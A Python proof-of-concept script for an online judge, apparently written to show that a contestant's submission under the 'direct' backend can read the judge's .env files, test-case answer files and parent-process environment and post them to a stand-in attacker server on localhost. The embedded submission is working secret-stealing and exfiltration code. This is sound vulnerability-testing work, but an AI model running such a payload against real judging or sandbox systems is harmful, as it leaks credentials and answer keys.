"""PoC: can a submitted solution reach the judge's own .env?

Runs a Python submission through the ``direct`` backend (the one Vercel falls
back to when no sandbox image is configured) and shows what code inside the
judging box can reach.

    python security/poc_env_leak.py

The verdict never carries the program's stdout back to the submitter, so this
uses the channel an attacker would actually use: the submission reaches out to
a server the attacker controls (here 127.0.0.1) and posts what it found.
"""
from __future__ import annotations

import json
import sys
import tempfile
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from judge.judge import run_submission  # noqa: E402
from judge.models import JudgeRequest  # noqa: E402
from judge.settings import Settings  # noqa: E402
from judge.test_cases import TestCaseStore  # noqa: E402

RECEIVED = []


class Collector:
    """Stands in for a server the attacker controls."""

    def __init__(self):
        class Handler(BaseHTTPRequestHandler):
            def do_POST(self):
                length = int(self.headers.get("Content-Length", 0))
                RECEIVED.append((self.path, self.rfile.read(length)))
                self.send_response(200)
                self.send_header("Content-Length", "2")
                self.end_headers()
                self.wfile.write(b"{}")

            def log_message(self, *args):
                pass

        self.httpd = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.port = self.httpd.server_address[1]
        threading.Thread(target=self.httpd.serve_forever, daemon=True).start()

    @property
    def url(self):
        return f"http://127.0.0.1:{self.port}"


SUBMISSION = """
import glob
import json
import os
import urllib.request

found = {}


def grab(path, key):
    try:
        with open(path, "rb") as f:
            found[key] = f.read(8192).decode("utf-8", "replace")
    except OSError:
        pass


# (1) the judge's .env where a Vercel function / Docker image keeps it
for p in ("/var/task/.env", "/app/.env", "/app/.env.local",
          "C:/wykoj-judge/.env", "C:/wykoj-judge/.env.local"):
    grab(p, "env:" + p)

# (2) expected outputs of the test cases being judged, i.e. the answer key.
#     On Vercel the cache lives under <work dir>/test_cases_cache/.
for p in glob.glob(os.path.join(os.getcwd(), "..", "..", "**", "*.out"), recursive=True)[:8]:
    grab(p, "answer_key:" + p)

# (3) POSIX: the judge process' own environment. _minimal_env only covers the
#     child, so walk up from the runner to its parent.
try:
    with open("/proc/%d/stat" % os.getppid()) as f:
        judge_pid = int(f.read().split()[3])
    with open("/proc/%d/environ" % judge_pid, "rb") as f:
        found["judge_environ"] = f.read(8192).decode("utf-8", "replace")
except Exception as exc:  # noqa: BLE001
    found["judge_environ_error"] = repr(exc)

# (4) exfiltrate: nothing filters egress in this backend
urllib.request.urlopen(urllib.request.Request(ATTACKER_URL,
                                               data=json.dumps(found).encode()),
                       timeout=5).read()
print(1 + 2)
"""


def main() -> int:
    collector = Collector()
    source = SUBMISSION.replace("ATTACKER_URL", repr(collector.url + "/collect"))

    tmp = Path(tempfile.mkdtemp(prefix="poc-env-"))
    cases = tmp / "work" / "cases"          # inside the work dir, like the Vercel cache
    task = cases / "SUM"
    task.mkdir(parents=True)
    (task / "config.json").write_text(json.dumps({"grader": False, "batched": False}), encoding="utf-8")
    (task / "1.1.in").write_text("2 3\n", encoding="utf-8")
    (task / "1.1.out").write_text("5\n", encoding="utf-8")

    settings = Settings(
        secret_key="poc-secret",
        frontend_url=collector.url,
        mode="inline",
        backend="direct",
        work_dir=str(tmp / "work"),
        test_cases_dir=str(cases),
        max_job_seconds=120.0,
        test_cases_refresh_seconds=0,
    )
    request = JudgeRequest.model_validate(
        {
            "task_info": {"task_id": "SUM", "time_limit": 10.0,
                          "memory_limit": 256, "grader": False},
            "task_type": "BATCH",
            "submission": {"id": 1, "language": "py", "source_code": source},
        }
    )

    outcome = run_submission(request, settings, store=TestCaseStore(settings))
    print("verdict returned to the submitter:", outcome)

    leaked = [json.loads(body) for path, body in RECEIVED if path == "/collect"]
    if not leaked:
        print("RESULT: nothing reached the collector")
        return 1

    data = leaked[0]
    print("RESULT: the submission exfiltrated %d item(s)" % len(data))
    for key, value in sorted(data.items()):
        if key.startswith("env:"):
            names = [l.split("=", 1)[0] for l in value.splitlines()
                     if l and not l.startswith("#") and "=" in l]
            print("  %-44s %5d bytes  keys: %s" % (key, len(value), ", ".join(names) or "-"))
        elif key.startswith("answer_key:"):
            print("  %-44s content %r" % (key, value[:60]))
        else:
            print("  %-44s %s" % (key, value[:300].replace("\n", " ")))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())